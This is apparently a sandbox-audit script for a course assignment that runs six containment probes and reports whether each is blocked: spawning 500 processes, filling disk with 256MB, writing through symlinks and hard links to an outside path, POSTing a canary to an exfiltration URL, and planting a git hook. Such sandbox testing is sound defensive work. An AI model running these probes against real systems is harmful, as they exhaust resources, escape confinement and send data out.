"""Diagnostic audit script for Assignment 3.4: prints exact exception class, errno, and message for each probe."""
import errno
import os
import subprocess
import urllib.request

from probes import EXFIL_URL, GIT_HOOKS, OUTSIDE, WORKSPACE, disk_probe, git_hook_probe


def audit_fork():
    procs = []
    try:
        for i in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED", None, None, f"spawned 500 processes"
    except OSError as e:
        return "blocked", type(e).__name__, errno.errorcode.get(e.errno, str(e.errno)), f"spawned={len(procs)}, err={e}"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def audit_disk():
    # Check both /tmp and WORKSPACE explicitly, plus default disk_probe()
    default_res = disk_probe()
    details = []
    for label, d in [("tmp", "/tmp"), ("workspace", WORKSPACE)]:
        p = os.path.join(d, ".d24_audit_fill.bin")
        try:
            with open(p, "wb") as f:
                for i in range(256):
                    f.write(os.urandom(1 << 20))
                    f.flush()
            details.append(f"{label}:LEAKED(256MB)")
        except OSError as e:
            details.append(f"{label}:{type(e).__name__}({errno.errorcode.get(e.errno, e.errno)}):{e}")
        finally:
            if os.path.isfile(p):
                try:
                    os.remove(p)
                except OSError:
                    pass
    return default_res, "DiskAudit", "N/A", " | ".join(details)


def audit_link(fn, link_name):
    link = os.path.join(WORKSPACE, link_name)
    try:
        fn(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
        return "LEAKED", None, None, f"wrote through {link} -> {OUTSIDE}"
    except OSError as e:
        return "blocked", type(e).__name__, errno.errorcode.get(e.errno, str(e.errno)), str(e)
    finally:
        if os.path.lexists(link):
            try:
                os.remove(link)
            except OSError:
                pass


def audit_exfil(canary: str):
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED", None, None, f"POST to {EXFIL_URL} succeeded"
    except OSError as e:
        reason = getattr(e, "reason", None)
        code = getattr(e, "code", None)
        inner_errno = getattr(reason, "errno", None) if reason else getattr(e, "errno", None)
        ename = f"HTTP_{code}" if code else errno.errorcode.get(inner_errno, str(inner_errno))
        return "blocked", type(e).__name__, ename, str(e)


def audit_git_hook():
    res = git_hook_probe()
    hook_path = os.path.join(GIT_HOOKS, ".d24_probe_hook")
    if res == "LEAKED":
        return "LEAKED", None, None, f"wrote {hook_path}"
    try:
        with open(hook_path, "w", encoding="utf-8") as f:
            f.write("# audit\n")
        os.remove(hook_path)
        return res, None, None, "unexpected success"
    except OSError as e:
        return res, type(e).__name__, errno.errorcode.get(e.errno, str(e.errno)), str(e)


if __name__ == "__main__":
    import sys
    canary = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_AUDIT"
    checks = [
        ("fork_bomb", audit_fork()),
        ("disk_fill", audit_disk()),
        ("symlink_traversal", audit_link(os.symlink, "audit_symlink")),
        ("hard_link", audit_link(os.link, "audit_hardlink")),
        ("exfiltration", audit_exfil(canary)),
        ("git_hook_persist", audit_git_hook()),
    ]
    for name, (res, exc, err, msg) in checks:
        print(f"{name:20s} | result={res:8s} | exc={str(exc):16s} | errno={str(err):12s} | {msg}")
